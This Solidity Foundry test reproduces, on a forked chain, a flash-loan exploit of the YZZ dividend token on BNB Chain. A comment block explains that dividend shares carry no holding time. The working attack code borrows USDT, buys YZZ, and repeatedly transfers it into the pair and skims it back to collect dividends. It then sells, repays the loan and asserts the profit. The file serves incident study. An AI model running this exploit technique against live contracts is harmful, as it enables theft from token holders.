// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~0.73 WBNB (the attacker's profit; the transaction paid 3,769 USDT of YZZ dividends, most of it to other YZZ holders)
// Attacker : https://bscscan.com/address/0x00000000b2d97d8f8e6d5787c809c3ba0b0bc1ce
// Attack Contract : https://bscscan.com/address/0x45f123dfdd9f58504f78bf51b52b7be18e4a1227
// Vulnerable Contract : https://bscscan.com/address/0x5b2bced4f5b836be8b3f7d29f4bd560a08ca6d43
// Attack Tx : https://bscscan.com/tx/0x07b1e13beaeba2537b2c82c939e967d2326a6a2be103150135c405aea1067ca8

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0x5b2bced4f5b836be8b3f7d29f4bd560a08ca6d43#code
// Dividend tracker (ETHBack_Dividend_Tracker) : https://bscscan.com/address/0x8f2e5c5ad4154a4ba8282b28783c7ac099cdded6#code

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133171254706515971
//
// YZZ is a fee token whose dividends are paid in USDT by a tracker contract (ETHBack_Dividend_Tracker). The tracker keeps
// one share per YZZ held, and the YZZ contract mirrors every balance change into it. Each time YZZ is transferred into
// the YZZ/WBNB pair, the token first sells part of its own YZZ for WBNB, swaps the reward part to USDT, credits that USDT
// to the tracker pro rata to the shares held at that moment, and then pays the sender's accrued USDT to the sender. The
// shares carry no holding time, so a holder that has just bought YZZ is paid as if it had held it all along. The attacker
// flash-borrows 2,362.23 USDT from a DODO pool, buys 152,350,299 raw units of YZZ (about 43% of the pair), transfers its
// YZZ into the pair and takes it back with skim() three times (each transfer triggers one dividend payment that it
// collects), then transfers the rest into the pair and sells it, swaps the dividends and the sale proceeds into WBNB, repays
// the loan and keeps 0.7322 WBNB. The transaction was sent from an EOA (0x0000...c1ce) to the attack contract; here the
// test contract plays the attack contract. The profit equals the attack contract's net change to the wei (it held no WBNB
// before, and sent 732154964842385120 WBNB to the EOA at the end of the transaction). The test forks at the attack
// transaction (index 57 of its block); forking at block 37,819,058 gives 731771731415835752, because earlier transactions
// of the block moved the USDT/WBNB pair the flash-loan USDT is swapped through.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IDSP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function skim(address) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract YZZ_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant YZZ = IERC20(0x5B2bCEd4F5b836BE8B3F7D29f4Bd560A08cA6d43);
    IPair constant YZZ_PAIR = IPair(0xB3Ba73256cc12da3aDEA4DE4a1cdEC8A9891D8D9); // token0 = YZZ, token1 = WBNB
    IDSP constant DSP = IDSP(0xD5F05644EF5d0a36cA8C8B5177FfBd09eC63F92F);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    uint256 constant LOAN = 2_362_232_012_800_000_000_000;
    uint256 constant YZZ_BOUGHT = 152_350_299;

    uint256 usdtBefore;

    function setUp() public {
        // Fork at the attack transaction itself (index 57 of block 37,819,059): the earlier transactions of the block moved the
        // USDT/WBNB pair, and forking at block - 1 would give a different price for the flash-loan swap.
        vm.createSelectFork("bsc", bytes32(0x07b1e13beaeba2537b2c82c939e967d2326a6a2be103150135c405aea1067ca8));
        fundingToken = address(WBNB);
        vm.label(address(USDT), "USDT");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(YZZ), "YZZ");
        vm.label(address(YZZ_PAIR), "YZZ/WBNB pair");
        vm.label(address(DSP), "DODO DSP pool");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function testExploit() public balanceLog {
        // The default test contract address may already hold WBNB and USDT on BSC, so profit is a difference.
        uint256 wbnbBefore = WBNB.balanceOf(address(this));
        usdtBefore = USDT.balanceOf(address(this));

        DSP.flashLoan(LOAN, 0, address(this), abi.encode(address(DSP), address(USDT), LOAN)); // non-empty data triggers the callback

        // The attack contract sent its whole WBNB balance to the EOA; here it stays, and the difference is the profit.
        uint256 profit = WBNB.balanceOf(address(this)) - wbnbBefore;
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        assertEq(profit, 732_154_964_842_385_120);
    }

    function DSPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        USDT.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);

        // 1. Buy YZZ: USDT -> WBNB on PancakeSwap, then the WBNB into the YZZ/WBNB pair.
        swap(address(USDT), address(WBNB), LOAN);
        WBNB.transfer(address(YZZ_PAIR), WBNB.balanceOf(address(this)));
        YZZ_PAIR.swap(YZZ_BOUGHT, 0, address(this), "");

        // 2. Move YZZ into the pair and skim it back three times (93%, 90%, 80% of the balance). Each transfer into
        // the pair makes YZZ pay out dividends by current shares, and the attacker's shares are now most of the supply.
        uint256[3] memory pct = [uint256(93), 90, 80];
        for (uint256 i = 0; i < 3; i++) {
            YZZ.transfer(address(YZZ_PAIR), YZZ.balanceOf(address(this)) * pct[i] / 100);
            YZZ_PAIR.skim(address(this));
        }

        // 3. Transfer the rest into the pair (one more dividend payment) and sell it.
        YZZ.transfer(address(YZZ_PAIR), YZZ.balanceOf(address(this)));
        (uint256 rYzz, uint256 rWbnb,) = YZZ_PAIR.getReserves();
        uint256 amountIn = YZZ.balanceOf(address(YZZ_PAIR)) - rYzz;
        // The attack contract priced the sale with the 0.3% fee formula, a little under what the 0.25% pair would pay.
        YZZ_PAIR.swap(0, amountIn * 997 * rWbnb / (rYzz * 1000 + amountIn * 997), address(this), "");

        // 4. Turn that WBNB back into USDT (the loan plus the dividends) and repay the loan.
        swap(address(WBNB), address(USDT), WBNB.balanceOf(address(this)));
        USDT.transfer(address(DSP), LOAN);

        // 5. Swap the USDT left over (dividends) into WBNB.
        swap(address(USDT), address(WBNB), USDT.balanceOf(address(this)) - usdtBefore);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
